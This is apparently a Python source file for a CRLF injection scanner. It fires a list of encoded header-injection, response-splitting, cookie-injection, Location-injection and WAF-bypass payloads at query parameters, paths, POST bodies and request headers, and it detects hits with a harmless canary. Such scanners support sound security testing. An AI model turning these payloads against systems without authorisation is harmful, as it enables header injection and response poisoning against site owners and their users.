"""
CRLF Injection Scanner v2.0

Detects:
1. HTTP header injection via CRLF (%0d%0a)
2. Response splitting
3. Header reflection in response
4. Set-Cookie injection
5. XSS via CRLF (injecting Content-Type or body)
6. Encoding bypasses (double encode, unicode, UTF-16, %0a-only)
7. POST body CRLF injection
8. Location header reflection
9. WAF-specific bypass payloads

Integrates with: main_v3 pipeline
"""

import re
import asyncio
import aiohttp
from typing import Dict, List, Optional
from dataclasses import dataclass
from urllib.parse import urlparse, parse_qs, urlunparse, quote
from loguru import logger

# Unique canary for detection (random-looking, won't appear naturally)
_CANARY = "MdCrlf7x9q"

@dataclass
class CRLFResult:
    url: str
    parameter: str
    vulnerable: bool = False
    crlf_type: str = ""          # header_inject, response_split, cookie_inject, location_reflect
    payload_used: str = ""
    evidence: str = ""           # Injected header found in response
    injected_header: str = ""    # The header that was injected
    confidence: float = 0.0
    severity: str = "high"


# ──────────────────────────────────────────────────────────────
# CRLF payloads — inject a custom header "X-CRLF: <canary>"
# NOTE: aiohttp normalizes raw \r\n bytes in URLs, so only
#       percent-encoded forms actually reach the server.
# ──────────────────────────────────────────────────────────────
CRLF_PAYLOADS: List[tuple] = [
    # ── Standard CRLF (CR+LF) ─────────────────────
    (f"%0d%0aX-CRLF:%20{_CANARY}", "url_encoded"),
    (f"%0d%0aX-CRLF:{_CANARY}", "url_encoded_nospace"),

    # ── LF-only (some servers accept LF without CR) ──
    (f"%0aX-CRLF:%20{_CANARY}", "lf_only"),
    (f"%0aX-CRLF:{_CANARY}", "lf_only_nospace"),

    # ── CR-only ────────────────────────────────────
    (f"%0dX-CRLF:%20{_CANARY}", "cr_only"),

    # ── Double URL encoding ─────────────────────────
    (f"%250d%250aX-CRLF:%20{_CANARY}", "double_encoded"),
    (f"%250aX-CRLF:%20{_CANARY}", "double_encoded_lf"),

    # ── Triple URL encoding ─────────────────────────
    (f"%25250d%25250aX-CRLF:%20{_CANARY}", "triple_encoded"),

    # ── Unicode / UTF-8 multi-byte CRLF variants ───
    (f"%E5%98%8A%E5%98%8DX-CRLF:%20{_CANARY}", "unicode_utf8"),
    (f"%c4%8d%c4%8aX-CRLF:%20{_CANARY}", "unicode_c4"),

    # ── UTF-16 encoded CR+LF ──────────────────────
    (f"%u000d%u000aX-CRLF:%20{_CANARY}", "utf16_crlf"),
    (f"%u000aX-CRLF:%20{_CANARY}", "utf16_lf"),

    # ── Space / tab prefix (WAF bypass) ────────────
    (f"%0d%0a%20X-CRLF:%20{_CANARY}", "space_prefix"),
    (f"%0d%0a%09X-CRLF:%20{_CANARY}", "tab_prefix"),

    # ── Null byte + CRLF ──────────────────────────
    (f"%00%0d%0aX-CRLF:%20{_CANARY}", "null_crlf"),
    (f"%00%0aX-CRLF:%20{_CANARY}", "null_lf"),

    # ── Backspace / vertical tab / form feed ──────
    (f"%08%0d%0aX-CRLF:%20{_CANARY}", "backspace_crlf"),
    (f"%0b%0aX-CRLF:%20{_CANARY}", "vtab_lf"),
    (f"%0c%0aX-CRLF:%20{_CANARY}", "formfeed_lf"),

    # ── Set-Cookie injection ───────────────────────
    (f"%0d%0aSet-Cookie:%20{_CANARY}=1", "cookie_inject"),
    (f"%0aSet-Cookie:%20{_CANARY}=1", "cookie_inject_lf"),
    (f"%250d%250aSet-Cookie:%20{_CANARY}=1", "cookie_inject_dbl"),

    # ── Response splitting (full body injection) ──
    (f"%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<crlf>{_CANARY}</crlf>",
     "response_split"),
    (f"%0aContent-Type:%20text/html%0a%0a<crlf>{_CANARY}</crlf>",
     "response_split_lf"),

    # ── Location header injection ─────────────────
    (f"%0d%0aLocation:%20https://crlf.{_CANARY}.test/", "location_inject"),
    (f"%0aLocation:%20https://crlf.{_CANARY}.test/", "location_inject_lf"),

    # ── Chunked-encoding header injection (WAF bypass) ──
    (f"%0d%0aTransfer-Encoding:%20chunked%0d%0a%0d%0a0%0d%0a%0d%0aX-CRLF:%20{_CANARY}",
     "chunked_bypass"),

    # ── Response queue poisoning (inject full second HTTP response) ──
    (f"%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<rqp>{_CANARY}</rqp>",
     "response_queue_poison"),
    (f"%0a%0aHTTP/1.1%20200%20OK%0aContent-Type:%20text/html%0a%0a<rqp>{_CANARY}</rqp>",
     "response_queue_poison_lf"),

    # ── Hop-by-hop header abuse ──
    (f"%0d%0aConnection:%20X-CRLF-Header%0d%0aX-CRLF:%20{_CANARY}",
     "hop_by_hop"),
]


class CRLFScanner:
    """CRLF Injection detection engine v2.0."""

    def __init__(self, config=None):
        self.timeout = 10
        self.max_params = 6
        self._semaphore = asyncio.Semaphore(8)
        self._max_body_read = 50_000  # 50 KB body read limit

    async def scan(
        self, url: str, session: aiohttp.ClientSession, waf_name: Optional[str] = None,
    ) -> List[CRLFResult]:
        """Test URL parameters for CRLF injection."""
        results: List[CRLFResult] = []
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)

        if not params:
            # Test path-based and POST body CRLF even with no query params
            path_result = await self._test_path_crlf(url, session)
            if path_result:
                results.append(path_result)
            post_results = await self._test_post_body_crlf(url, session)
            results.extend(post_results)
            return results

        logger.debug(f"[CRLF] Testing {len(params)} params on {url[:60]}")

        for pname in list(params.keys())[:self.max_params]:
            for payload, ptype in CRLF_PAYLOADS:
                result = await self._test_crlf(url, pname, params, payload, ptype, session)
                if result:
                    results.append(result)
                    break  # Found for this param, move on

        # Also test path injection
        path_result = await self._test_path_crlf(url, session)
        if path_result:
            results.append(path_result)

        # POST body CRLF
        post_results = await self._test_post_body_crlf(url, session)
        results.extend(post_results)

        # Header-based CRLF (Referer, X-Forwarded-For, Cookie)
        hdr_results = await self._test_header_crlf(url, session)
        results.extend(hdr_results)

        if results:
            logger.info(f"[CRLF] Found {len(results)} CRLF issues on {url[:60]}")

        return results

    # ── Parameter-based CRLF ─────────────────────────────────

    async def _test_crlf(
        self, url: str, param: str, params: Dict,
        payload: str, ptype: str, session: aiohttp.ClientSession,
    ) -> Optional[CRLFResult]:
        """Test a single CRLF payload on a query parameter."""
        async with self._semaphore:
            try:
                test_url = self._inject_param(url, param, params, f"test{payload}")

                async with session.get(
                    test_url, ssl=False,
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                    allow_redirects=False,
                ) as resp:
                    return self._analyze_response(url, param, payload, ptype, resp,
                                                  await self._safe_read_body(resp))
            except Exception as e:
                logger.debug(f"[CRLF] Test error: {e}")
        return None

    # ── Path-based CRLF ──────────────────────────────────────

    async def _test_path_crlf(
        self, url: str, session: aiohttp.ClientSession,
    ) -> Optional[CRLFResult]:
        """Test CRLF injection in the URL path segment."""
        parsed = urlparse(url)

        # Test subset of payloads (standard + LF-only + double-encoded)
        for payload, ptype in CRLF_PAYLOADS[:7]:
            async with self._semaphore:
                try:
                    crlf_path = parsed.path.rstrip('/') + '/' + f"test{payload}"
                    test_url = urlunparse((
                        parsed.scheme, parsed.netloc, crlf_path,
                        '', parsed.query, '',
                    ))

                    async with session.get(
                        test_url, ssl=False,
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                        allow_redirects=False,
                    ) as resp:
                        result = self._analyze_response(
                            url, "[path]", f"path/{payload}", ptype, resp,
                            await self._safe_read_body(resp),
                        )
                        if result:
                            return result
                except Exception as _exc:
                    logger.debug(f"Suppressed Exception: {_exc}")
                    continue
        return None

    # ── POST body CRLF ───────────────────────────────────────

    async def _test_post_body_crlf(
        self, url: str, session: aiohttp.ClientSession,
    ) -> List[CRLFResult]:
        """Test CRLF injection via POST body parameters."""
        results: List[CRLFResult] = []

        post_payloads = [
            (f"param=test%0d%0aX-CRLF:%20{_CANARY}",
             "application/x-www-form-urlencoded", "post_urlencoded"),
            (f"param=test%0aX-CRLF:%20{_CANARY}",
             "application/x-www-form-urlencoded", "post_lf_only"),
            ('{"param":"test\\r\\nX-CRLF: ' + _CANARY + '"}',
             "application/json", "post_json"),
        ]

        for body, ct, ptype in post_payloads:
            async with self._semaphore:
                try:
                    async with session.post(
                        url, data=body, ssl=False,
                        headers={"Content-Type": ct},
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                        allow_redirects=False,
                    ) as resp:
                        result = self._analyze_response(
                            url, "[POST body]", body[:80], ptype, resp,
                            await self._safe_read_body(resp),
                        )
                        if result:
                            results.append(result)
                            break  # One hit per URL
                except Exception as _exc:
                    logger.debug(f"Suppressed Exception: {_exc}")
                    continue

        return results

    # ── Header-based CRLF ────────────────────────────────────

    async def _test_header_crlf(
        self, url: str, session: aiohttp.ClientSession,
    ) -> List[CRLFResult]:
        """Test CRLF injection via request headers that backends may reflect.

        Targets: Referer, X-Forwarded-For, X-Custom-Header, Cookie value.
        Some reverse proxies / apps reflect these into response headers.
        """
        results: List[CRLFResult] = []
        crlf_seqs = [
            ("%0d%0a", "crlf"),
            ("%0a", "lf"),
            ("%250d%250a", "dbl"),
        ]

        header_vectors = [
            ("Referer", f"https://example.com/page"),
            ("X-Forwarded-For", "127.0.0.1"),
            ("X-Forwarded-Host", "example.com"),
            ("X-Custom-Header", "test"),
            ("Cookie", "session=abc"),
            ("X-Original-URL", "/test"),
        ]

        for hdr_name, base_val in header_vectors:
            for seq, seq_label in crlf_seqs:
                async with self._semaphore:
                    try:
                        inject_val = f"{base_val}{seq}X-CRLF:%20{_CANARY}"
                        headers = {hdr_name: inject_val}
                        async with session.get(
                            url, headers=headers, ssl=False,
                            timeout=aiohttp.ClientTimeout(total=self.timeout),
                            allow_redirects=False,
                        ) as resp:
                            result = self._analyze_response(
                                url, f"[header:{hdr_name}]",
                                f"{hdr_name}: {inject_val[:80]}",
                                f"hdr_{seq_label}", resp,
                                await self._safe_read_body(resp),
                            )
                            if result:
                                results.append(result)
                                break  # One hit per header, move on
                    except Exception as _exc:
                        logger.debug(f"Suppressed Exception: {_exc}")
                        continue
            if results:
                break  # Found a header CRLF, stop testing others

        return results

    # ── Unified response analysis ────────────────────────────

    def _analyze_response(
        self, url: str, param: str, payload: str, ptype: str,
        resp: aiohttp.ClientResponse, body: str,
    ) -> Optional[CRLFResult]:
        """Centralized CRLF detection: checks headers, cookies, body, Location."""

        # 1) Custom header reflection  (X-CRLF: <canary>)
        crlf_hdr = resp.headers.get("X-CRLF", "")
        if _CANARY in crlf_hdr:
            return CRLFResult(
                url=url, parameter=param, vulnerable=True,
                crlf_type="header_inject",
                payload_used=payload,
                evidence=f"Injected header reflected: X-CRLF: {crlf_hdr}",
                injected_header=f"X-CRLF: {_CANARY}",
                confidence=0.95, severity="high",
            )

        # 2) Set-Cookie injection
        if "cookie_inject" in ptype:
            for sc in resp.headers.getall("Set-Cookie", []):
                if f"{_CANARY}=1" in sc:
                    return CRLFResult(
                        url=url, parameter=param, vulnerable=True,
                        crlf_type="cookie_inject",
                        payload_used=payload,
                        evidence=f"Cookie injected: {sc}",
                        injected_header=f"Set-Cookie: {_CANARY}=1",
                        confidence=0.95, severity="critical",
                    )

        # 3) Response splitting — canary tag in body
        if "response_split" in ptype and body:
            if f"<crlf>{_CANARY}</crlf>" in body:
                return CRLFResult(
                    url=url, parameter=param, vulnerable=True,
                    crlf_type="response_split",
                    payload_used=payload,
                    evidence="Response splitting: body injected via CRLF",
                    injected_header="Content-Type + body",
                    confidence=0.95, severity="critical",
                )

        # 4) Location header injection
        if "location_inject" in ptype:
            location = resp.headers.get("Location", "")
            if _CANARY in location:
                return CRLFResult(
                    url=url, parameter=param, vulnerable=True,
                    crlf_type="location_inject",
                    payload_used=payload,
                    evidence=f"Location header injected: {location[:120]}",
                    injected_header=f"Location: https://crlf.{_CANARY}.test/",
                    confidence=0.95, severity="critical",
                )

        # 5) Transfer-Encoding / chunked injection
        if "chunked" in ptype:
            te = resp.headers.get("Transfer-Encoding", "")
            if "chunked" in te.lower():
                crlf_hdr2 = resp.headers.get("X-CRLF", "")
                if _CANARY in crlf_hdr2:
                    return CRLFResult(
                        url=url, parameter=param, vulnerable=True,
                        crlf_type="header_inject_chunked",
                        payload_used=payload,
                        evidence="Header injected via chunked TE bypass",
                        injected_header=f"X-CRLF: {_CANARY}",
                        confidence=0.90, severity="critical",
                    )

        # 6) Response queue poisoning — canary in second response body
        if "response_queue_poison" in ptype and body:
            if f"<rqp>{_CANARY}</rqp>" in body:
                return CRLFResult(
                    url=url, parameter=param, vulnerable=True,
                    crlf_type="response_queue_poison",
                    payload_used=payload,
                    evidence="HTTP response queue poisoning via CRLF — full second response injected",
                    injected_header="HTTP/1.1 200 OK + body",
                    confidence=0.95, severity="critical",
                )

        # 7) Generic reflection — canary appears in any response header value
        for hdr_name, hdr_val in resp.headers.items():
            if _CANARY in hdr_val and hdr_name.lower() not in ("x-crlf",):
                return CRLFResult(
                    url=url, parameter=param, vulnerable=True,
                    crlf_type="header_reflect",
                    payload_used=payload,
                    evidence=f"Canary reflected in header: {hdr_name}: {hdr_val[:100]}",
                    injected_header=f"{hdr_name}: {hdr_val[:60]}",
                    confidence=0.85, severity="high",
                )

        return None

    # ── Helpers ───────────────────────────────────────────────

    async def _safe_read_body(self, resp: aiohttp.ClientResponse) -> str:
        """Read body with size limit to avoid OOM on large responses."""
        try:
            raw = await resp.content.read(self._max_body_read)
            return raw.decode("utf-8", errors="replace")
        except Exception:
            return ""

    def _inject_param(self, url: str, param: str, params: Dict, value: str) -> str:
        """Build URL with injected parameter value without double-encoding payloads."""
        parsed = urlparse(url)
        parts = []
        for k, v in params.items():
            if k == param:
                # Don't re-encode — payload already contains %xx sequences
                parts.append(f"{quote(k, safe='')}={value}")
            else:
                val = v[0] if isinstance(v, list) else v
                parts.append(f"{quote(k, safe='')}={quote(str(val), safe='')}")
        new_query = '&'.join(parts)
        return urlunparse((
            parsed.scheme, parsed.netloc, parsed.path,
            parsed.params, new_query, parsed.fragment,
        ))
